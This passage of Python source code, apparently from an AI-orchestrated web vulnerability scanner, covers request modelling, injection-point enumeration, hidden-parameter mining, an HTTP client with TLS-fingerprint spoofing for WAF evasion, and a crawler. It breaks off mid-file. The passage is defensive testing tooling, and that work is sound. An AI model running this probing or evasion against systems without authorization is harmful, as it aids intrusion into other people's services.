"""
Native deterministic web-audit engine (#14).

The AI ReAct loop is great at orchestration but a small local model cannot hand-craft
exploits (the live runs proved it: placeholder payloads, missed the obvious SQLi). This
module does the grunt work deterministically and fast, so the AI only has to orchestrate:

    crawl  →  enumerate insertion points  →  PASSIVE audit (signatures on every response)
           →  ACTIVE audit (SQLi/XSS/LFI/SSRF/… via error / boolean-diff / time / OAST)
           →  structured findings (each with real evidence)

Design:
  * async httpx with a concurrency cap — hundreds of probes in seconds (vs one curl-per-SSH).
  * separate deterministic core (this file) from the AI brain (the engine calls it as ONE tool).
  * every finding carries concrete evidence (the differential, the error, the timing, the OAST hit).

This file contains the HTTP model, crawler, passive/active auditors and orchestration.
Detector fixture results establish only the exercised cases; competitive equivalence,
browser execution and deployment compatibility require separate evidence.
"""
from __future__ import annotations

import asyncio
import base64 as _b64
import hashlib as _hashlib
import hmac as _hmac
import html as _htmlmod
import json
import logging
import os
import re
import urllib.parse as _url
from dataclasses import dataclass, field
from html.parser import HTMLParser
from typing import Optional

# Import all advanced scanners
from agenticscanner.scanners.graphql_scanner import scan_graphql, GraphQLFinding
from agenticscanner.scanners.http_smuggling import scan_http_smuggling, SmugglingFinding
from agenticscanner.scanners.deserialization import scan_deserialization, DeserializationFinding
from agenticscanner.scanners.prototype_pollution import scan_prototype_pollution, PrototypePollutionFinding
from agenticscanner.scanners.auth_flaws import scan_auth_flaws, AuthFinding
from agenticscanner.scanners.websocket_scanner import scan_websocket, WebSocketFinding
from agenticscanner.scanners.cache_deception import scan_cache_deception, CacheDeceptionFinding
from agenticscanner.scanners.dom_clobbering import scan_dom_clobbering, DomClobberingFinding
from agenticscanner.scanners.postmessage import scan_postmessage, PostMessageFinding

# TLS fingerprinted client for WAF evasion
try:
    from agenticscanner.scanners.transport_tls import create_tls_client, TLSFingerprintedClient, TLSRequest, TLSResponse
    _TLS_CLIENT_AVAILABLE = True
except ImportError:
    _TLS_CLIENT_AVAILABLE = False
    TLSFingerprintedClient = None  # type: ignore
    TLSRequest = None  # type: ignore
    TLSResponse = None  # type: ignore
from agenticscanner.scanners.race_conditions import scan_race_conditions, RaceConditionFinding
from agenticscanner.scanners.file_upload import scan_file_upload, FileUploadFinding
from agenticscanner.scanners.subdomain_takeover import scan_subdomain_takeover, SubdomainTakeoverFinding
from agenticscanner.scanners.tech_fingerprinting import scan_tech_fingerprinting, FingerprintFinding
from agenticscanner.scanners.js_analysis import scan_js_analysis, JSAnalysisFinding
from agenticscanner.scanners.advanced_ssrf import scan_advanced_ssrf, AdvancedSSRFFinding
from agenticscanner.scanners.advanced_xxe import scan_advanced_xxe, XXEFinding
from agenticscanner.scanners.advanced_ssti import scan_advanced_ssti, SSTIFinding
from agenticscanner.scanners.advanced_sqli import scan_advanced_sqli, SQLiFinding
from agenticscanner.scanners.advanced_xss import scan_advanced_xss, XSSFinding
from agenticscanner.scanners.api_security import scan_api_security, APISecurityFinding

logger = logging.getLogger(__name__)

# login-bypass gating (see ActiveAuditor._is_auth_point): only probe OR-based auth bypass on
# plausible credential fields / forms — never on search / comment / filter inputs.
_AUTH_FIELD = re.compile(r"user|usr|login|logon|signin|logon|e-?mail|mail|pass|pwd|uname|uid|"
                         r"account|auth|\bpw\b|credential", re.I)
_PW_FIELD = re.compile(r"pass|pwd|passwd|^pw$", re.I)
# statuses that mean "blocked / rejected", NOT "authenticated" — a flip INTO one of these is a WAF
# or validation response, not a login bypass, so it must not count as the auth signal.
_BLOCK_STATUS = {400, 401, 403, 406, 409, 422, 429}

# Headers worth treating as injection points — apps commonly trust these.
INJECTABLE_HEADERS = ("User-Agent", "Referer", "X-Forwarded-For", "X-Forwarded-Host",
                      "X-Real-IP", "X-Api-Version")

# Framework-internal form fields — never useful SQLi/XSS insertion points (they are opaque
# state blobs; injecting just breaks them and wastes the budget).
SKIP_FIELDS = {"__viewstate", "__viewstategenerator", "__eventvalidation", "__eventtarget",
               "__eventargument", "__viewstateencrypted", "__requestverificationtoken",
               "__prm", "__async", "authenticity_token", "csrf_token", "csrfmiddlewaretoken",
               "user_token", "xsrf_token", "_token"}
_UPLOAD_FIELD = re.compile(r"file|upload|avatar|image|photo|document|attachment|import|media", re.I)

DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")


# ── data model ──────────────────────────────────────────────────────────────
@dataclass
class Request:
    method: str = "GET"
    url: str = ""
    headers: dict = field(default_factory=dict)
    body: Optional[str | bytes] = None     # raw text or binary/multipart body
    content_type: str = ""                # 'form' | 'json' | '' (GET)

    def key(self) -> str:
        """Dedup key — method + path + sorted param NAMES (values ignored)."""
        p = _url.urlparse(self.url)
        qnames = sorted(k for k, _ in _url.parse_qsl(p.query, keep_blank_values=True))
        bnames = []
        if self.body and self.content_type == "form":
            bnames = sorted(k for k, _ in _url.parse_qsl(self.body, keep_blank_values=True))
        elif self.body and self.content_type == "json":
            try:
                bnames = sorted(json.loads(self.body).keys())
            except Exception:
                bnames = ["<json>"]
        return f"{self.method} {p.scheme}://{p.netloc}{p.path}?{','.join(qnames)}|{','.join(bnames)}"


@dataclass
class Response:
    status: int = 0
    headers: dict = field(default_factory=dict)
    text: str = ""
    url: str = ""
    elapsed_ms: float = 0.0
    error: str = ""
    first_status: int = 0          # status of the FIRST hop before redirects (== status if none)
    chain_set_cookie: bool = False  # any response across the redirect chain issued a Set-Cookie

    @property
    def length(self) -> int:
        return len(self.text)


@dataclass
class InsertionPoint:
    """One injectable location in a request (a query param, a body field, a header, a cookie
    or a path segment). `mutate()` returns a NEW request with a value placed here."""
    kind: str                              # query | body | header | cookie | path
    name: str
    base: Request
    original: str = ""

    def mutate(self, value: str, mode: str = "replace") -> Request:
        """Return a copy of the base request with `value` at this insertion point.
        mode='replace' overwrites the original value; mode='append' keeps it and appends."""
        new_val = (self.original + value) if mode == "append" else value
        r = Request(method=self.base.method, url=self.base.url,
                    headers=dict(self.base.headers), body=self.base.body,
                    content_type=self.base.content_type)
        if self.kind == "query":
            p = _url.urlparse(r.url)
            pairs = _url.parse_qsl(p.query, keep_blank_values=True)
            pairs = [(k, new_val if k == self.name else v) for k, v in pairs]
            r.url = p._replace(query=_url.urlencode(pairs)).geturl()
        elif self.kind == "path":
            p = _url.urlparse(r.url)
            segs = p.path.split("/")
            for i, s in enumerate(segs):
                if s == self.original:
                    segs[i] = _url.quote(new_val, safe="")
                    break
            r.url = p._replace(path="/".join(segs)).geturl()
        elif self.kind == "body" and (r.content_type == "form" or r.content_type == "application/x-www-form-urlencoded"):
            pairs = _url.parse_qsl(r.body or "", keep_blank_values=True)
            pairs = [(k, new_val if k == self.name else v) for k, v in pairs]
            r.body = _url.urlencode(pairs)
        elif self.kind == "body" and (r.content_type == "json" or r.content_type == "application/json"):
            try:
                obj = json.loads(r.body or "{}")
                # self.name is a JSON path ('id' OR nested 'filter.user_id' / 'items[0].id').
                _json_set(obj, self.name, new_val)
                r.body = json.dumps(obj)
            except Exception:
                pass
        elif self.kind == "header":
            r.headers = dict(r.headers)
            r.headers[self.name] = new_val
        elif self.kind == "cookie":
            r.headers = dict(r.headers)
            cookies = _parse_cookie_header(r.headers.get("Cookie", ""))
            cookies[self.name] = new_val
            r.headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
        return r


@dataclass
class WebFinding:
    category: str
    severity: str
    url: str
    param: str = ""
    evidence: str = ""
    technique: str = ""
    confidence: float = 0.6
    verified: bool = False

    def to_dict(self) -> dict:
        return {"category": self.category, "severity": self.severity, "url": self.url,
                "param": self.param, "evidence": self.evidence[:1500], "technique": self.technique,
                "confidence": self.confidence, "verified": self.verified}


def _parse_cookie_header(h: str) -> dict:
    out = {}
    for part in (h or "").split(";"):
        part = part.strip()
        if "=" in part:
            k, v = part.split("=", 1)
            out[k.strip()] = v.strip()
    return out


# JSON body insertion — recurse into nested objects/arrays so inner fields of modern REST/GraphQL
# bodies (e.g. {"filter":{"user_id":10},"tags":["a"]}) become injectable, not just top-level keys.
_JSON_PATH_TOKEN = re.compile(r"[^.\[\]]+|\[\d+\]")


def _json_leaves(obj, prefix: str = "") -> list:
    """Yield (json_path, scalar_value) for every scalar leaf in a nested JSON value.
    Paths look like 'filter.user_id' or 'items[0].id'. Bools/None are skipped (not injectable)."""
    out: list = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            out.extend(_json_leaves(v, f"{prefix}.{k}" if prefix else str(k)))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            out.extend(_json_leaves(v, f"{prefix}[{i}]"))
    elif isinstance(obj, (str, int, float)) and not isinstance(obj, bool):
        out.append((prefix, obj))
    return out


def _json_leaf_name(json_path: str) -> str:
    """The trailing FIELD name of a json path (ignoring [index] tokens) — for SKIP_FIELDS checks."""
    names = [t for t in _JSON_PATH_TOKEN.findall(json_path) if not t.startswith("[")]
    return names[-1] if names else json_path


def _json_set(root, path: str, value):
    """Set `value` at a dotted/bracket JSON `path` within `root` (mutates in place). No-op if the
    path does not resolve. Returns root."""
    toks = _JSON_PATH_TOKEN.findall(path)
    cur = root
    for i, tok in enumerate(toks):
        last = i == len(toks) - 1
        if tok.startswith("[") and tok.endswith("]"):
            j = int(tok[1:-1])
            if not isinstance(cur, list) or j >= len(cur):
                return root
            if last:
                cur[j] = value
            else:
                cur = cur[j]
        else:
            if not isinstance(cur, dict) or tok not in cur:
                return root
            if last:
                cur[tok] = value
            else:
                cur = cur[tok]
    return root


# ── insertion-point enumeration ─────────────────────────────────────────────
def enumerate_insertion_points(req: Request, include_headers: bool = True) -> list[InsertionPoint]:
    """Every injectable location in a request: query params, body fields, cookies,
    interesting headers, and path segments."""
    points: list[InsertionPoint] = []
    p = _url.urlparse(req.url)
    for k, v in _url.parse_qsl(p.query, keep_blank_values=True):
        points.append(InsertionPoint("query", k, req, v))
    if req.body and (req.content_type == "form" or req.content_type == "application/x-www-form-urlencoded"):
        for k, v in _url.parse_qsl(req.body, keep_blank_values=True):
            if k.lower() not in SKIP_FIELDS:
                points.append(InsertionPoint("body", k, req, v))
    elif req.body and (req.content_type == "json" or req.content_type == "application/json"):
        try:
            # recurse into nested objects/arrays: every scalar leaf (top-level AND deep) is injectable.
            for jpath, v in _json_leaves(json.loads(req.body)):
                if _json_leaf_name(jpath).lower() not in SKIP_FIELDS:
                    points.append(InsertionPoint("body", jpath, req, str(v)))
        except Exception:
            pass
    for k, v in _parse_cookie_header(req.headers.get("Cookie", "")).items():
        points.append(InsertionPoint("cookie", k, req, v))
    # numeric / id-looking path segments are classic IDOR/SQLi spots
    segs = [s for s in p.path.split("/") if s]
    for seg in segs:
        if seg.isdigit() or re.fullmatch(r"[0-9a-fA-F]{8,}", seg):
            points.append(InsertionPoint("path", seg, req, seg))
    # ALSO the TRAILING path segment when it's a text slug (a resource id) — /user/admin,
    # /article/first-post — a slug-based IDOR/SQLi surface the digit/hex rule alone misses. Restricted
    # to the last segment + non-asset to keep noise bounded (route prefixes/static files excluded).
    if segs:
        last = segs[-1]
        if (not last.isdigit() and not re.fullmatch(r"[0-9a-fA-F]{8,}", last)
                and re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._~-]{1,39}", last)
                and not re.search(r"\.(?:html?|php\d?|aspx?|jsp|do|js|css|png|jpe?g|gif|svg|ico|"
                                  r"woff2?|ttf|map|json|xml|txt|pdf|zip|csv)$", last, re.I)):
            points.append(InsertionPoint("path", last, req, last))
    if include_headers:
        for h in INJECTABLE_HEADERS:
            points.append(InsertionPoint("header", h, req, req.headers.get(h, "")))
    return points


# ── hidden-parameter mining (Arjun-style) ───────────────────────────────────
_PARAM_WORDLIST = (
    "id page pid uid user userid username name file filename path dir folder doc document "
    "url uri link redirect redirect_url return returnurl return_url next continue dest destination "
    "callback cb jsonp data q query search keyword s term category cat type kind sort order "
    "action act cmd command exec func function method op operation mode view show display "
    "debug test admin is_admin isadmin role perm access token auth key apikey api_key secret "
    "email mail to from lang locale language country ref referer referrer source src target "
    "format output ext image img photo avatar upload template tpl theme skin style include inc "
    "load require module plugin item product order_id account amount price qty quantity status "
    "state active enabled flag value val param field code hash sig signature nonce offset limit "
    "start count num number index report export print preview draft step level width height size"
).split()


async def mine_hidden_params(client, base_req: "Request", baseline: "Response",
                             max_candidates: int = 96, batch: int = 16) -> list:
    """Arjun-style hidden GET parameter discovery. Adds batches of candidate param NAMES (each set to a
    unique canary) and keeps those whose canary REFLECTS in the response, or that consistently shift
    the response size vs a stable baseline — bisecting each reactive batch down to the exact param(s).
    Reflection-first, so it never floods the audit with phantom params. Returns discovered names."""
    if base_req.method != "GET":
        return []
    p = _url.urlparse(base_req.url)
    existing = {k for k, _ in _url.parse_qsl(p.query, keep_blank_values=True)}
    cands = [c for c in dict.fromkeys(_PARAM_WORDLIST) if c not in existing][:max_candidates]
    if not cands:
        return []
    canary = "zqmine" + format(abs(hash(base_req.url)) & 0xFFFFFF, "06x")
    base_len = baseline.length if baseline else 0
    try:                                        # baseline stability (dynamic pages jitter)
        b2 = await client.send(Request(method="GET", url=base_req.url, headers=dict(base_req.headers)))
        jitter = abs((b2.length if b2 else base_len) - base_len)
    except Exception:
        jitter = 0
    size_threshold = max(80, jitter * 3, int(0.03 * base_len))
    discovered: list = []

    def _url_with(names):
        pairs = _url.parse_qsl(p.query, keep_blank_values=True) + [(n, canary) for n in names]
        return p._replace(query=_url.urlencode(pairs)).geturl()

    async def _reactive(names) -> bool:
        try:
            r = await client.send(Request(method="GET", url=_url_with(names),
                                          headers=dict(base_req.headers)))
        except Exception:
            return False
        if not r or not r.status:
            return False
        if canary in (r.text or ""):
            return True                          # reflected -> definitely a live parameter
        return bool(base_len) and abs(r.length - base_len) > size_threshold

    async def _bisect(names):
        if not names or not await _reactive(names):
            return
        if len(names) == 1:
            discovered.append(names[0])
            return
        mid = len(names) // 2
        await _bisect(names[:mid])
        await _bisect(names[mid:])

    for i in range(0, len(cands), batch):
        if len(discovered) >= 12:                # cap per endpoint
            break
        await _bisect(cands[i:i + batch])
    return discovered


# ── HTML parsing (links + forms) ────────────────────────────────────────────
class _LinkFormParser(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links: list[str] = []
        self.forms: list[dict] = []
        self._cur: Optional[dict] = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag in ("script", "link", "iframe") and (a.get("src") or a.get("href")):
            self.links.append(a.get("src") or a.get("href"))
        elif tag == "form":
            self._cur = {"action": a.get("action", ""), "method": (a.get("method") or "get").lower(),
                         "inputs": {}}
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            name = a.get("name")
            input_type = (a.get("type") or "").lower()
            if tag == "input" and input_type in {"submit", "button", "reset", "image"}:
                return
            if name:
                self._cur["inputs"][name] = a.get("value", "test")

    def handle_endtag(self, tag):
        if tag == "form" and self._cur is not None:
            self.forms.append(self._cur)
            self._cur = None


def parse_links_and_forms(base_url: str, html: str) -> tuple[list[str], list[Request]]:
    """Extract same-document links (absolute) and form Requests from an HTML page."""
    parser = _LinkFormParser()
    try:
        parser.feed(html)
    except Exception:
        pass
    links = []
    for href in parser.links:
        if href.startswith(("javascript:", "mailto:", "#", "data:", "tel:")):
            continue
        links.append(_url.urljoin(base_url, href))
    forms: list[Request] = []
    for f in parser.forms:
        action = _url.urljoin(base_url, f["action"] or base_url)
        inputs = f["inputs"] or {"q": "test"}
        if f["method"] == "post":
            forms.append(Request(method="POST", url=action, content_type="form",
                                 body=_url.urlencode(inputs),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"}))
        else:
            u = _url.urlparse(action)
            merged = _url.parse_qsl(u.query, keep_blank_values=True) + list(inputs.items())
            forms.append(Request(method="GET", url=u._replace(query=_url.urlencode(merged)).geturl()))
    return links, forms


# Endpoint paths hide in JS/JSON string literals (SPAs/APIs) as ROOT-RELATIVE paths the bare-URL
# regex (which only matches absolute http(s)://) misses — e.g. fetch("/api/users"),
# url:'/rest/user/login', "/graphql". Harvest quoted root-relative paths that look like ENDPOINTS
# (api/rest/graphql/versioned routes, or any path carrying a query) and skip static assets, so the
# auditor reaches API parameters on modern apps the HTTP crawler otherwise under-covers.
_STATIC_EXT_RE = re.compile(r'\.(?:js|mjs|css|png|jpe?g|gif|svg|ico|woff2?|ttf|otf|eot|map|webp|avif|'
                            r'mp4|webm|mp3|wav|pdf|zip|gz|json5?)(?:$|\?)', re.I)
# Static ASSETS fetched only to MINE for endpoints — carry no useful insertion points, so they are
# not audit targets and must not consume the crawl's page budget. Deliberately EXCLUDES .json (a JSON
# API response IS an audit target).
_ASSET_URL_RE = re.compile(r'\.(?:js|mjs|css|png|jpe?g|gif|svg|ico|woff2?|ttf|otf|eot|map|webp|avif|'
                           r'mp4|webm|mp3|wav|pdf|zip|gz)(?:$|\?|/|$)', re.I)
_API_PATH_RE = re.compile(
    r'''["'`](/(?:api|rest|graphql|gql|v\d{1,2}|service|services|rpc|ajax|internal|data|query|search|'''
    r'''users?|accounts?|auth|orders?|products?|cart|admin|upload|download|files?)'''
    r'''[A-Za-z0-9_./\-]*(?:\?[^"'`\s<>]{0,160})?)["'`]''', re.I)
_QUERY_PATH_RE = re.compile(r'''["'`](/[A-Za-z0-9_./\-]{1,120}\?[A-Za-z0-9_][^"'`\s<>]{0,160})["'`]''')


def harvest_endpoints(base_url: str, body: str, limit: int = 60) -> list[str]:
    """Extract ROOT-RELATIVE endpoint paths from a response body (JS/JSON/HTML) — the API routes a
    bare-URL (http://) regex misses. Returns absolute, same-document-joined URLs; static assets are
    skipped. Bounded by `limit` to keep the crawl cheap."""
    if not body:
        return []
    out, seen = [], set()
    for rx in (_API_PATH_RE, _QUERY_PATH_RE):
        for m in rx.finditer(body):
            p = m.group(1)
            if _STATIC_EXT_RE.search(p) or p in seen:
                continue
            seen.add(p)
            out.append(_url.urljoin(base_url, p))
            if len(out) >= limit:
                return out
    return out


# ── async HTTP client ───────────────────────────────────────────────────────
class HttpClient:
    """Async httpx wrapper with a concurrency cap and optional upstream proxy (route through
    a Kali SOCKS/HTTP proxy for consistent egress on targets only reachable from the box).
    
    Supports optional TLS fingerprinted client (curl_cffi) for WAF evasion via
    browser impersonation (JA3/JA4 spoofing).
    """

    def __init__(
        self, concurrency: int = 12, timeout: float = 12.0, proxy: str = "",
        default_headers: Optional[dict] = None, verify: bool = False,
        tls_client=None,
    ):
        self.concurrency = concurrency
        self.timeout = timeout
        self.proxy = proxy or None
        self.verify = verify
        self.default_headers = {"User-Agent": DEFAULT_UA, "Accept": "*/*"}
        if default_headers:
            self.default_headers.update(default_headers)
        self._client = None
        self._sem = None
        self._throttle_until = 0.0     # monotonic time until which all probes back off (429 adaptive)
        self._retry_429 = 3            # retries per request when the target rate-limits (429)
        # TLS fingerprinted client (curl_cffi) for browser impersonation
        self._tls_client = tls_client

    async def __aenter__(self):
        import asyncio
        import httpx
        
        # Initialize TLS client if provided
        if self._tls_client is not None:
            await self._tls_client.__aenter__()
            return self
        
        self._sem = asyncio.Semaphore(self.concurrency)
        limits = httpx.Limits(max_connections=self.concurrency + 4,
                              max_keepalive_connections=self.concurrency)
        kwargs = dict(timeout=self.timeout, follow_redirects=True, verify=self.verify,
                      limits=limits, headers=self.default_headers)
        if self.proxy:
            kwargs["proxies"] = self.proxy
        self._client = httpx.AsyncClient(**kwargs)
        return self

    async def __aexit__(self, *exc):
        if self._tls_client is not None:
            await self._tls_client.__aexit__(*exc)
        if self._client:
            await self._client.aclose()

    def reset_auth_session(self):
        """A new credential attempt must not reuse an old authenticated identity."""
        for key in list(self.default_headers):
            if key.lower() in {"cookie", "authorization"}:
                del self.default_headers[key]
        if self._client is not None:
            self._client.cookies.clear()
            for key in ("cookie", "authorization"):
                self._client.headers.pop(key, None)
        if self._tls_client is not None:
            self._tls_client.reset_auth_session()

    async def _wait_backoff(self, delay: float):
        import asyncio
        await asyncio.sleep(delay)

    async def send(self, req: Request, follow_redirects: Optional[bool] = None) -> Response:
        import time as _t
        
        # Use TLS fingerprinted client if available
        if self._tls_client is not None:
            # Convert Request to TLSRequest format
            tls_req = TLSRequest(
                method=req.method,
                url=req.url,
                headers=dict(self.default_headers),
                body=req.body,
                content_type=req.content_type,
            )
            tls_req.headers.update(req.headers or {})
            
            # Handle redirects
            allow_redirects = follow_redirects if follow_redirects is not None else True

            # Make request via TLS client
            tls_resp = await self._tls_client.send(tls_req, follow_redirects=allow_redirects)
            
            # Convert TLSResponse to Response
            return Response(
                status=tls_resp.status,
                headers=tls_resp.headers,
                text=tls_resp.text,
                url=tls_resp.url,
                first_status=tls_resp.first_status,
                elapsed_ms=tls_resp.elapsed_ms,
            )
        
        # Fallback to httpx
        import httpx
        async with self._sem:
            headers = dict(self.default_headers)
            headers.update(req.headers or {})
            kw = {} if follow_redirects is None else {"follow_redirects": follow_redirects}
            attempts = 0
            while True:
                # Honor an active adaptive throttle: once the target starts rate-limiting, ALL in-flight
                # probes slow down (not just the one that got 429'd).
                _wait = self._throttle_until - _t.monotonic()
                if _wait > 0:
                    await self._wait_backoff(min(_wait, 5.0))
                t0 = _t.perf_counter()
                try:
                    resp = await self._client.request(
                        req.method, req.url,
                        headers=headers,
                        content=(req.body.encode() if isinstance(req.body, str) else req.body),
                        **kw,
                    )
                    # RATE-LIMIT backoff: a 429 is throttling, NOT a real result — comparing a 200 to a
                    # 429 is what produced the brokencrystals phantom boolean-diff SQLi/NoSQLi. Retry
                    # after a short (Retry-After-aware, capped) wait so the differential checks see the
                    # TRUE response, and throttle every concurrent probe while the target is limiting.
                    if resp.status_code == 429 and attempts < self._retry_429:
                        attempts += 1
                        _ra = resp.headers.get("retry-after", "")
                        try:
                            _delay = float(_ra) if _ra else 0.0
                        except ValueError:
                            _delay = 0.0
                        _delay = min(max(_delay, 0.5 * (2 ** attempts)), 8.0)
                        self._throttle_until = _t.monotonic() + _delay
                        await self._wait_backoff(_delay)
                        continue
                    text = resp.text
                    hist = list(resp.history)
                    first_status = hist[0].status_code if hist else resp.status_code
                    chain_set_cookie = any("set-cookie" in r.headers for r in hist + [resp])
                    return Response(status=resp.status_code, headers=dict(resp.headers),
                                    text=text, url=str(resp.url),
                                    elapsed_ms=(_t.perf_counter() - t0) * 1000,
                                    first_status=first_status, chain_set_cookie=chain_set_cookie)
                except (httpx.HTTPError, OSError) as e:
                    return Response(status=0, url=req.url,
                                    elapsed_ms=(_t.perf_counter() - t0) * 1000,
                                    error=f"{type(e).__name__}: {e}")


# ── crawler + site map ──────────────────────────────────────────────────────
@dataclass
class SiteMap:
    seed: str
    requests: list[Request] = field(default_factory=list)
    responses: dict = field(default_factory=dict)   # request.key() -> Response
    passive: list[WebFinding] = field(default_factory=list)
    origins_covered: set = field(default_factory=set)
    classes_covered: set = field(default_factory=set)
    coverage_by_class: dict = field(default_factory=dict)
    coverage: dict = field(default_factory=lambda: {
        "status": "completed_configured_work",
        "errors": [],
        "pending_urls": 0,
        "multi_origin": {"origins": [], "origin_count": 0},
        "semantic": {"classes": [], "class_count": 0, "by_class": {}},
    })


class Crawler:
    """Async same-origin BFS crawler that builds a SiteMap of requests (GET pages + forms)."""

    def __init__(self, client: HttpClient, max_pages: int = 40, max_depth: int = 3,
                 same_host_only: bool = True):
        self.client = client
        self.max_pages = max_pages
        self.max_depth = max_depth
        self.same_host_only = same_host_only

    async def crawl(self, seed: str) -> SiteMap:
        sm = SiteMap(seed=seed)
        seed_host = _url.urlparse(seed).netloc
        seen_pages: set = set()
        seen_reqkeys: set = set()
        frontier = [(seed, 0)]
        # Seed from robots.txt + sitemap.xml BEFORE the BFS. CTF/app "hidden" stage paths live in
        # Disallow entries and <loc> tags — never linked from any page, so a pure link crawl misses
        # them (this is exactly the CTF's robots.txt stage clue that was never fetched).
        for extra in await self._seed_paths(seed):
            if extra.split("#")[0] not in seen_pages:
                frontier.append((extra, 1))
        audited = 0
        fetched = 0
        max_fetches = self.max_pages * 6          # hard ceiling incl. mined assets (safety bound)
        while frontier and audited < self.max_pages and fetched < max_fetches:
            url, depth = frontier.pop(0)
            norm = url.split("#")[0]
            if norm in seen_pages or depth > self.max_depth:
                continue
            seen_pages.add(norm)
            req = Request(method="GET", url=norm)
            fetched += 1
            # Progress output every 5 pages
            if fetched % 5 == 1 or fetched == 1:
                print(f"[web_audit] crawl: fetched {fetched}/{max_fetches}, audited {audited}/{self.max_pages}, frontier {len(frontier)}")
            try:
                resp = await self.client.send(req)
            except Exception as exc:
                sm.coverage["errors"].append({"stage": "fetch", "error_type": type(exc).__name__})
                continue
            if resp.error or not resp.status or resp.status in {401, 403, 429}:
                sm.coverage["errors"].append({"stage": "fetch", "reason": "unusable_response", "status_code": resp.status})
                continue
            # A server error is not an active-audit target, but its body can still contain recovery
            # links or a login form. Mine those links for discovery without adding the error page to
            # sm.requests/sm.responses or synthesizing insertion points from it.
            discovery_only = resp.status >= 500
            if discovery_only:
                sm.coverage["errors"].append({"stage": "fetch", "reason": "unusable_response", "status_code": resp.status})
            ctype = resp.headers.get("content-type", "")
            # JS/CSS/font/image responses are fetched ONLY to MINE them for endpoints — they carry no
            # useful insertion points, so they are NOT audit targets and must NOT consume the page
            # budget (that budget is exactly what the API endpoints they reveal need). Keep the body
            # for mining below; everything else is a real audit target.
            is_asset = bool(_ASSET_URL_RE.search(norm)) or any(
                a in ctype for a in ("javascript", "ecmascript", "text/css", "font/", "image/"))
            if not discovery_only:
                seen_reqkeys.add(req.key())
                sm.responses[req.key()] = resp
                if not is_asset:
                    sm.requests.append(req)
                    audited += 1
            # JSON API endpoint: if the response is a JSON OBJECT, synthesize a JSON-BODY request so
            # the auditor exercises its JSON insertion points. Previously the HTML crawler never built
            # a json request, so the enumerate/apply json-body code was dead (Gemini's finding). Only
            # scalar top-level fields become insertion points.
            if not discovery_only and resp.status and "json" in ctype and resp.text:
                try:
                    obj = json.loads(resp.text)
                    if isinstance(obj, dict):
                        scalars = {k: v for k, v in obj.items()
                                   if isinstance(v, (str, int, float, bool))
                                   and k.lower() not in SKIP_FIELDS}
                        if scalars:
                            jreq = Request(method="POST", url=norm, content_type="json",
                                           body=json.dumps(scalars),
                                           headers={"Content-Type": "application/json"})
                            if jreq.key() not in seen_reqkeys:
                                seen_reqkeys.add(jreq.key())
                                sm.requests.append(jreq)
                except Exception:
                    pass
            # Mine for links/endpoints from markup AND from JavaScript bundles — SPA route/API paths
            # (/rest/*, /api/*) live inside the JS, not the HTML shell, so excluding javascript here
            # was why API apps (Juice Shop, brokencrystals) got near-zero coverage. parse_links_and_forms
            # on a JS body is harmless (no HTML tags), and harvest_endpoints then mines the JS strings.
            if resp.status and resp.text and ("html" in ctype or "xml" in ctype or "json" in ctype
                                              or "javascript" in ctype or "ecmascript" in ctype or not ctype):
                links, forms = parse_links_and_forms(norm, resp.text)
                # Also harvest bare URLs from the body: RSS/XML/JSON put endpoints in TEXT nodes
                # (e.g. <link>http://.../ReadNews.aspx?id=0</link>), not in href attributes.
                links += re.findall(r'https?://[^\s"\'<>()]+', resp.text or "")
                # Harvest ROOT-RELATIVE API/endpoint paths from JS/JSON string literals (SPA/API apps
                # load these via fetch/axios, so they never appear as <a href> or absolute URLs).
                api_links = harvest_endpoints(norm, resp.text or "")
                api_set = set(api_links)
                links += api_links
                if discovery_only:
                    links.extend(fr.url for fr in forms)
                else:
                    for fr in forms:
                        if fr.key() not in seen_reqkeys:
                            seen_reqkeys.add(fr.key())
                            sm.requests.append(fr)
                seed_scheme = _url.urlparse(seed).scheme or "http"
                prio_add, norm_add = [], []
                for link in links:
                    is_api = link in api_set
                    try:
                        lp = _url.urlparse(link)
                    except ValueError:
                        # A harvested "link" (regex-scraped from inline JS/JSON/text) can carry an
                        # unbalanced '['/']' that makes urlsplit read a malformed IPv6 host and raise
                        # ValueError("Invalid IPv6 URL"). Skip THIS one link — a single bad URL must
                        # never abort the whole crawl (that produced a 0-findings run on testasp).
                        continue
                    if lp.netloc and lp.netloc != seed_host:
                        # Cross-host: re-point APP endpoints (has a query, or an app-page
                        # extension) to the SCANNED host — the injectable pages show up in the
                        # RSS feed under a sibling host; skip genuinely external sites.
                        if lp.query or re.search(r"\.(aspx?|php[3457]?|jspx?|do|action|cgi|pl)$", lp.path or "", re.I):
                            link = f"{seed_scheme}://{seed_host}{lp.path}" + (f"?{lp.query}" if lp.query else "")
                        else:
                            continue
                    nl = link.split("#")[0]
                    if nl and nl not in seen_pages:
                        (prio_add if is_api else norm_add).append((nl, depth + 1))
                # Crawl discovered API/endpoint routes FIRST (on API/SPA apps they ARE the audit
                # targets that matter), then the rest — so the page budget is spent on endpoints, not
                # on nav chrome / marketing pages.
                frontier[0:0] = prio_add
                frontier.extend(norm_add)
        # ── Multi-origin and semantic coverage (COVER-1) ──
        origins = set()
        for req in sm.requests:
            try:
                host = _url.urlparse(req.url).netloc.lower()
                if host:
                    origins.add(host)
            except Exception:
                pass
        sm.origins_covered = origins

        classes = set()
        by_class = {}
        for finding in sm.passive:
            cat = finding.category
            classes.add(cat)
            by_class[cat] = by_class.get(cat, 0) + 1
        sm.classes_covered = classes
        sm.coverage_by_class = dict(sorted(by_class.items()))

        sm.coverage["pending_urls"] = len({url.split("#")[0] for url, depth in frontier
                                           if url.split("#")[0] not in seen_pages and depth <= self.max_depth})
        sm.coverage["multi_origin"] = {
            "origins": sorted(origins),
            "origin_count": len(origins),
        }
        sm.coverage["semantic"] = {
            "classes": sorted(classes),
            "class_count": len(classes),
            "by_class": by_class,
        }
        if sm.coverage["pending_urls"] or sm.coverage["errors"]:
            sm.coverage["status"] = "incomplete"
        return sm

    async def _seed_paths(self, seed: str) -> list[str]:
